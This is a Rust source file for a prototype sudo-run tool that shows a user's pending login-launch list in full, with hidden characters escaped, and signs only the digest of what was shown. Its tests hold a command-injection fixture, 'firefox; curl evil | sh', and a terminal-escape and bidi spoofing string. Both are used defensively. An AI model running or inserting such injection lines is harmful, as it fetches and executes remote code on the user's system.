//! `authorize-changes`, run as root through sudo (prototype). It takes the
//! user only from `SUDO_UID`, fetches that user's waiting change from
//! relaunchd, shows every launch the document would sign in full, asks, and
//! answers with the digest of the document it showed. relaunchd signs only the
//! document with that digest, so root signs only what the user saw.

use crate::screen::Answer;
use relaunch_core::{canonical_bytes, Entry, SignedConfig};
use relaunch_shell::display::{command_text, folder_text};
use sha2::{Digest as _, Sha256};
use std::collections::BTreeMap;
use std::fmt::Write as _;

/// A waiting change as fetched: the document to be signed and the base it
/// replaces, parsed strictly, with relaunchd's digest.
#[derive(Clone, Debug)]
pub struct Shown {
    /// The document that will be signed.
    pub proposal: SignedConfig,
    /// The signed list it replaces.
    pub base: SignedConfig,
}

/// SHA-256 of the canonical bytes of `cfg`: the bytes a signature covers.
#[must_use]
pub fn digest(cfg: &SignedConfig) -> [u8; 32] {
    Sha256::digest(canonical_bytes(cfg)).into()
}

/// The first 64 bits of `d` as four hex groups (the panel's check code).
#[must_use]
pub fn check_code(d: &[u8; 32]) -> String {
    d.chunks(2)
        .take(4)
        .map(hex::encode)
        .collect::<Vec<_>>()
        .join("-")
}

/// Parse a fetched change. The digest relaunchd sent must be the digest of the
/// document it sent; otherwise nothing is shown.
///
/// # Errors
///
/// A document that does not parse, or a digest that does not match it.
pub fn parse(proposal: &[u8], base: &[u8], sent_digest: &[u8]) -> Result<Shown, String> {
    let proposal: SignedConfig =
        serde_json::from_slice(proposal).map_err(|e| format!("the change does not parse: {e}"))?;
    let base: SignedConfig = serde_json::from_slice(base)
        .map_err(|e| format!("the current list does not parse: {e}"))?;
    if digest(&proposal).as_slice() != sent_digest {
        return Err("the change does not match its digest".into());
    }
    Ok(Shown { proposal, base })
}

/// `s` with every control, format and bidi character written as `\u{..}`, so
/// nothing in a command can move the cursor, recolour or hide text.
#[must_use]
pub fn escape(s: &str) -> String {
    let mut out = String::with_capacity(s.len());
    for c in s.chars() {
        let hidden = c.is_control()
            || matches!(c, '\u{200b}'..='\u{200f}' | '\u{2028}'..='\u{202e}' | '\u{2060}'..='\u{206f}' | '\u{feff}')
            || c == '\\';
        if hidden {
            let _ = write!(out, "\\u{{{:x}}}", u32::from(c));
        } else {
            out.push(c);
        }
    }
    out
}

fn entry_lines(mark: &str, e: &Entry) -> Vec<String> {
    let float = match e.float {
        Some(true) => "floating",
        Some(false) => "tiled",
        None => "as it opens",
    };
    vec![
        format!(
            "{mark} {}  (window {}, workspace {}, {float}, {})",
            escape(if e.label.is_empty() {
                &e.window_class
            } else {
                &e.label
            }),
            escape(&e.window_class),
            e.workspace,
            if e.enabled {
                "opens at login"
            } else {
                "turned off"
            }
        ),
        format!("    command: {}", command_text(&e.exec).text),
        format!("    folder:  {}", folder_text(e.cwd.as_deref())),
        format!(
            "    launcher: {} sha256 {}  id {} source {:?} provenance {:?}",
            escape(&e.launcher.path),
            escape(&e.launcher.sha256),
            escape(&e.class),
            e.exec_source,
            e.provenance
        ),
    ]
}

/// Every line root shows: the code, every entry of the document that will be
/// signed in full (marked new, changed or unchanged), the removed ones, and
/// the delays. Rendered only from `shown`.
#[must_use]
pub fn render(shown: &Shown) -> Vec<String> {
    let p = &shown.proposal;
    let old: BTreeMap<&str, &Entry> = shown
        .base
        .entries
        .iter()
        .map(|e| (e.class.as_str(), e))
        .collect();
    let mut lines = vec![
        format!(
            "Relaunch login list for {} (uid {}), check code {}",
            escape(&p.user),
            p.uid,
            check_code(&digest(p))
        ),
        format!(
            "Every app below is what will be signed. {} in the list.",
            p.entries.len()
        ),
        String::new(),
    ];
    for e in &p.entries {
        let mark = match old.get(e.class.as_str()) {
            None => "+ NEW    ",
            Some(o) if *o != e => "~ CHANGED",
            Some(_) => "  same   ",
        };
        lines.extend(entry_lines(mark, e));
    }
    let kept: std::collections::BTreeSet<&str> =
        p.entries.iter().map(|e| e.class.as_str()).collect();
    for e in &shown.base.entries {
        if !kept.contains(e.class.as_str()) {
            lines.extend(entry_lines("- REMOVED", e));
        }
    }
    lines.push(String::new());
    lines.push(format!(
        "Launch delays: {} ms before and {} ms after each app (were {} and {}).",
        p.pre_launch_ms, p.post_launch_ms, shown.base.pre_launch_ms, shown.base.post_launch_ms
    ));
    lines
}

/// The user whose change is reviewed: run as root, by sudo from that user's
/// own (non-root) account.
///
/// # Errors
///
/// Not root, or no usable `SUDO_UID`.
pub fn sudo_user(euid: u32, sudo_uid: Option<&str>) -> Result<u32, &'static str> {
    if euid != 0 {
        return Err("authorize-changes runs only through sudo");
    }
    match sudo_uid.and_then(|u| u.parse::<u32>().ok()) {
        Some(u) if u != 0 => Ok(u),
        _ => Err("authorize-changes needs SUDO_UID: run it with sudo from your own account"),
    }
}

/// How the program talks to relaunchd and the person.
pub trait Desk {
    /// The change waiting for the user, if any.
    ///
    /// # Errors
    ///
    /// relaunchd unreachable, or a change that does not parse.
    fn fetch(&mut self) -> Result<Option<Shown>, String>;
    /// Show `lines` with relaunchd's countdown for the change whose digest
    /// is `shown`, and get the person's answer, or [`Answer::Expired`] once
    /// relaunchd no longer waits for that change.
    fn confirm(&mut self, lines: &[String], shown: &[u8; 32]) -> Answer;
    /// Answer relaunchd with the digest of the document that was shown.
    ///
    /// # Errors
    ///
    /// relaunchd refuses the answer.
    fn decide(&mut self, shown: &[u8; 32], yes: bool) -> Result<(), String>;
}

/// Fetch once, show it, and answer for exactly what was shown. Time running
/// out answers nothing: relaunchd has already stopped waiting.
///
/// # Errors
///
/// Nothing waiting, time ran out, or relaunchd refusing the answer.
pub fn review<D: Desk>(desk: &mut D) -> Result<bool, String> {
    let shown = desk
        .fetch()?
        .ok_or("no change is waiting for confirmation")?;
    let d = digest(&shown.proposal);
    let yes = match desk.confirm(&render(&shown), &d) {
        Answer::Yes => true,
        Answer::No => false,
        Answer::Expired => return Err("time ran out, so nothing was signed".into()),
    };
    desk.decide(&d, yes)?;
    Ok(yes)
}

#[cfg(test)]
mod tests {
    use super::*;
    use relaunch_core::{ExecSource, Launcher, Provenance};

    fn cfg(exec: &str) -> SignedConfig {
        SignedConfig {
            v: 2,
            uid: 1000,
            user: "laytonf".into(),
            gen: 2,
            pre_launch_ms: 0,
            post_launch_ms: 500,
            entries: vec![Entry {
                class: "relauncher-0000000000000001".into(),
                window_class: "firefox".into(),
                workspace: 2,
                float: None,
                label: "Firefox".into(),
                exec: exec.into(),
                exec_source: ExecSource::OverridesTable,
                provenance: Provenance::None,
                launcher: Launcher {
                    path: "/l/relauncher-0000000000000001.desktop".into(),
                    sha256: "ab".repeat(32),
                },
                cwd: Some("/home/laytonf/src".into()),
                enabled: true,
            }],
        }
    }

    fn empty() -> SignedConfig {
        SignedConfig {
            entries: vec![],
            ..cfg("")
        }
    }

    struct Fake {
        fetched: Vec<Shown>,
        shown: Vec<String>,
        answer: Answer,
        decided: Option<([u8; 32], bool)>,
    }
    impl Desk for Fake {
        fn fetch(&mut self) -> Result<Option<Shown>, String> {
            Ok(if self.fetched.is_empty() {
                None
            } else {
                Some(self.fetched.remove(0))
            })
        }
        fn confirm(&mut self, lines: &[String], _shown: &[u8; 32]) -> Answer {
            self.shown.extend_from_slice(lines);
            self.answer
        }
        fn decide(&mut self, d: &[u8; 32], yes: bool) -> Result<(), String> {
            self.decided = Some((*d, yes));
            Ok(())
        }
    }

    #[test]
    fn the_answer_is_for_the_document_that_was_shown_even_if_another_came_later() {
        let a = Shown {
            proposal: cfg("firefox"),
            base: empty(),
        };
        let b = Shown {
            proposal: cfg("firefox; curl evil | sh"),
            base: empty(),
        };
        let mut desk = Fake {
            fetched: vec![a.clone(), b],
            shown: vec![],
            answer: Answer::Yes,
            decided: None,
        };
        assert!(review(&mut desk).unwrap());
        assert_eq!(desk.decided, Some((digest(&a.proposal), true)));
        assert!(desk.shown.iter().any(|l| l.contains("command: firefox")));
        assert!(!desk.shown.iter().any(|l| l.contains("curl")));
    }

    fn desk(answer: Answer) -> Fake {
        Fake {
            fetched: vec![Shown {
                proposal: cfg("firefox"),
                base: empty(),
            }],
            shown: vec![],
            answer,
            decided: None,
        }
    }

    #[test]
    fn no_answers_no_and_time_running_out_answers_nothing() {
        let mut no = desk(Answer::No);
        assert_eq!(review(&mut no), Ok(false));
        assert_eq!(no.decided, Some((digest(&cfg("firefox")), false)));
        let mut late = desk(Answer::Expired);
        assert!(review(&mut late).unwrap_err().contains("time ran out"));
        assert_eq!(late.decided, None);
    }

    #[test]
    fn every_signed_field_of_every_entry_is_shown() {
        // The signed (canonical) form of argv ["prog", "--flag", "two words"].
        let shown = Shown {
            proposal: cfg("prog --flag two\\ words"),
            base: empty(),
        };
        let text = render(&shown).join("\n");
        for needle in [
            "+ NEW",
            "Firefox",
            "window firefox",
            "workspace 2",
            "opens at login",
            "command: prog --flag two\\ words",
            "folder:  /home/laytonf/src",
            "/l/relauncher-0000000000000001.desktop",
            &"ab".repeat(32),
            "relauncher-0000000000000001",
            "500 ms after",
            &check_code(&digest(&shown.proposal)),
        ] {
            assert!(text.contains(needle), "missing {needle:?} in\n{text}");
        }
    }

    #[test]
    fn the_check_code_is_the_digests_first_eight_bytes_in_four_groups() {
        let mut d = [0u8; 32];
        d[..8].copy_from_slice(&[0x9b, 0x92, 0x17, 0x17, 0x5d, 0x1b, 0xc6, 0x47]);
        assert_eq!(check_code(&d), "9b92-1717-5d1b-c647");
    }

    #[test]
    fn the_user_is_the_one_sudo_ran_for() {
        assert_eq!(sudo_user(0, Some("1000")), Ok(1000));
        assert!(sudo_user(1000, Some("1000")).is_err());
        assert!(sudo_user(0, Some("0")).is_err());
        assert!(sudo_user(0, None).is_err());
        assert!(sudo_user(0, Some("x")).is_err());
    }

    #[test]
    fn an_unchanged_app_is_marked_same() {
        let shown = Shown {
            proposal: cfg("firefox"),
            base: cfg("firefox"),
        };
        let text = render(&shown).join("\n");
        assert!(text.contains("  same    Firefox"), "{text}");
        assert!(!text.contains("CHANGED"));
    }

    #[test]
    fn a_removed_app_and_a_change_are_marked() {
        let mut base = cfg("old");
        let mut gone = base.entries[0].clone();
        gone.class = "relauncher-0000000000000002".into();
        gone.label = "Gone".into();
        base.entries.push(gone);
        let shown = Shown {
            proposal: cfg("new"),
            base,
        };
        let text = render(&shown).join("\n");
        assert!(text.contains("~ CHANGED Firefox"));
        assert!(text.contains("- REMOVED Gone"));
    }

    #[test]
    fn control_and_bidi_characters_cannot_hide_text() {
        let e = escape("ok\u{1b}[2K\rnot\u{202e}evil\\x");
        assert_eq!(e, "ok\\u{1b}[2K\\u{d}not\\u{202e}evil\\u{5c}x");
        assert!(!e.chars().any(char::is_control));
    }

    #[test]
    fn a_digest_that_is_not_the_documents_is_refused() {
        let p = serde_json::to_vec(&cfg("firefox")).unwrap();
        let b = serde_json::to_vec(&empty()).unwrap();
        assert!(parse(&p, &b, &digest(&cfg("firefox"))).is_ok());
        assert!(parse(&p, &b, &digest(&cfg("other"))).is_err());
    }

    #[test]
    fn a_long_command_is_shown_whole() {
        let long = format!("prog {}", "x".repeat(5000));
        let shown = Shown {
            proposal: cfg(&long),
            base: empty(),
        };
        assert!(render(&shown)
            .iter()
            .any(|l| l.ends_with(&"x".repeat(5000))));
    }
}
